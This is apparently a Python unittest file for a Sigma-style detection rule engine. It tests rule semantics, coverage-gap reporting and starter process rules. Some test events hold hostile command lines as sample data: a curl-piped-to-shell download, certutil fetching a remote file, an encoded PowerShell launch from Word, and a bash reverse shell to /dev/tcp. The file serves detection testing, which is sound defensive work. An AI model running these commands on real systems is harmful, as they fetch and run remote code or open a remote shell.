import os
import sys
import unittest
from pathlib import Path

sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))

import ruleEngine

RULES = Path(__file__).resolve().parents[2] / "rules"
FILE_EVENT = {"filename": "a.ps1", "filepath": r"C:\Users\x\Downloads\a.ps1"}


def process(image, command_line, parent="", product="windows"):
    return {
        "event_category": "process_creation",
        "os_product": product,
        "image_path": image,
        "command_line": command_line,
        "parent_image": parent,
    }


class SigmaSemanticsTests(unittest.TestCase):
    def fires(self, detection, telemetry=FILE_EVENT, **definition):
        rule = {
            "definition": {"detection": detection, **definition},
            "title": "t", "level": "high", "severity": "high",
            "description": "", "tags": [], "mitre_techniques": [],
        }
        return bool(ruleEngine.evaluate_sigma(telemetry, [rule]))

    def test_contains_all_requires_every_value(self):
        self.assertFalse(self.fires({"s": {"TargetFilename|contains|all": ["Downloads", "absent"]}, "condition": "s"}))
        self.assertTrue(self.fires({"s": {"TargetFilename|contains|all": ["Downloads", ".ps1"]}, "condition": "s"}))

    def test_of_them_quantifiers(self):
        detection = {"a": {"TargetFilename|contains": "Downloads"}, "b": {"TargetFilename|contains": "absent"}}
        self.assertTrue(self.fires({**detection, "condition": "1 of them"}))
        self.assertTrue(self.fires({**detection, "condition": "any of them"}))
        self.assertFalse(self.fires({**detection, "condition": "all of them"}))

    def test_wildcards_and_escapes(self):
        self.assertTrue(self.fires({"s": {"TargetFilename": r"*\a.ps1"}, "condition": "s"}))
        self.assertTrue(self.fires({"s": {"TargetFilename|endswith": r"\?.ps1".replace("\\?", "\\\\?")}, "condition": "s"}))
        self.assertFalse(self.fires({"s": {"TargetFilename": r"\*a.ps1"}, "condition": "s"}))

    def test_list_of_maps_is_an_or(self):
        detection = {"s": [{"TargetFilename|contains": "absent"}, {"TargetFilename|contains": "Downloads"}], "condition": "s"}
        self.assertTrue(self.fires(detection))

    def test_keywords_search_all_values(self):
        self.assertTrue(self.fires({"keywords": ["downloads"], "condition": "keywords"}))
        self.assertFalse(self.fires({"keywords": ["absent"], "condition": "keywords"}))

    def test_missing_field_does_not_match_text_none(self):
        self.assertFalse(self.fires({"s": {"Nope|contains": "none"}, "condition": "s"}))
        self.assertTrue(self.fires({"s": {"Nope": None}, "condition": "s"}))

    def test_file_events_do_not_satisfy_process_fields(self):
        self.assertFalse(self.fires({"s": {"Image|endswith": ".ps1"}, "condition": "s"}))

    def test_logsource_category_and_product_are_respected(self):
        detection = {"s": {"CommandLine|contains": "whoami"}, "condition": "s"}
        event = process(r"C:\Windows\System32\cmd.exe", "cmd /c whoami")
        self.assertTrue(self.fires(detection, event, logsource={"category": "process_creation", "product": "windows"}))
        self.assertFalse(self.fires(detection, event, logsource={"category": "process_creation", "product": "linux"}))
        self.assertFalse(self.fires(detection, event, logsource={"category": "registry_set"}))
        self.assertFalse(self.fires(detection, event, logsource={"service": "security"}))

    def test_windash_matches_slash_variants(self):
        detection = {"s": {"CommandLine|windash|contains": " -enc"}, "condition": "s"}
        self.assertTrue(self.fires(detection, process("x", "powershell /enc AAAA")))

    def test_unsupported_rules_are_reported_not_silent(self):
        for detection in (
            "{s: {CommandLine|base64offset|contains: x}, condition: s}",
            "{s: {CommandLine: x}, condition: s | count() > 5}",
            "{s: {CommandLine: x}, condition: missing}",
            "{s: {CommandLine: x}, timeframe: 5m, condition: s}",
        ):
            with self.subTest(detection), self.assertRaises(ValueError):
                ruleEngine.evaluate_custom_rule("sigma", f"title: t\ndetection: {detection}", None, FILE_EVENT)


class CoverageTests(unittest.TestCase):
    """A rule that can never match must say so instead of looking healthy."""

    def reason(self, selections, condition="s", **logsource):
        definition = {"detection": {**selections, "condition": condition}, "logsource": logsource}
        return ruleEngine._coverage_gap(definition)

    def test_uncollected_events_are_reported(self):
        port = {"s": {"DestinationPort": 4444}}
        self.assertEqual(
            self.reason(port, category="network_connection", product="windows"),
            "The Agent does not collect network_connection events")
        self.assertEqual(self.reason(port, product="azure", service="auditlogs"), "The Agent does not collect azure events")
        self.assertEqual(self.reason(port, product="windows", service="security"), "The Agent does not collect the security log")

    def test_uncollected_fields_are_reported_only_when_required(self):
        image, integrity = {"Image|endswith": r"\a.exe"}, {"IntegrityLevel": "High"}
        reason = "The Agent does not collect IntegrityLevel"
        self.assertEqual(self.reason({"s": integrity}, category="process_creation"), reason)
        self.assertEqual(self.reason({"s": {**image, **integrity}}, category="process_creation"), reason)
        self.assertEqual(self.reason({"a": image, "b": integrity}, "a and b", category="process_creation"), reason)
        # An alternative, or an exclusion, does not need the missing field.
        self.assertIsNone(self.reason({"s": [image, integrity]}, category="process_creation"))
        self.assertIsNone(self.reason({"a": image, "b": integrity}, "a or b", category="process_creation"))
        self.assertIsNone(self.reason({"a": image, "b": integrity}, "a and not b", category="process_creation"))

    def test_file_rules_cannot_name_the_program(self):
        self.assertEqual(
            self.reason({"s": {"Image|endswith": r"\a.exe"}}, category="file_event"), "The Agent does not collect Image")


class StarterProcessRuleTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        ruleEngine.reload_rules(RULES)

    def titles(self, *args, **kwargs):
        return {match["title"] for match in ruleEngine.evaluate_sigma(process(*args, **kwargs))}

    def test_every_starter_rule_is_supported(self):
        self.assertEqual([r["title"] for r in ruleEngine._SIGMA_RULES if r["unsupported_reason"]], [])

    def test_malicious_document_chain(self):
        titles = self.titles(
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "powershell -NoP -enc SQBFAFgAIAAoAE4AZQB3AA==",
            r"C:\Program Files\Microsoft Office\WINWORD.EXE",
        )
        self.assertLessEqual({"Office Application Spawning a Script Interpreter", "Encoded PowerShell Command Line"}, titles)

    def test_ordinary_powershell_is_quiet(self):
        self.assertEqual(
            self.titles(
                r"C:\Windows\System32\powershell.exe",
                r"powershell -ExecutionPolicy Bypass -File C:\scripts\nightly-backup-job.ps1",
                r"C:\Windows\explorer.exe",
            ),
            set(),
        )

    def test_download_utilities(self):
        title = "Windows Utility Downloading a Remote File"
        self.assertIn(title, self.titles(r"C:\Windows\System32\certutil.exe", "certutil -urlcache -f http://x a"))
        self.assertNotIn(title, self.titles(r"C:\Windows\System32\regsvr32.exe", "regsvr32 /i:local.dll"))

    def test_linux_rules(self):
        self.assertIn("Linux Download Piped to a Shell", self.titles("/bin/bash", "bash -c curl http://x | sh", product="linux"))
        self.assertIn("Linux Reverse Shell Command Line", self.titles("/bin/bash", "bash -i >& /dev/tcp/1.2.3.4/9 0>&1", product="linux"))


if __name__ == "__main__":
    unittest.main()
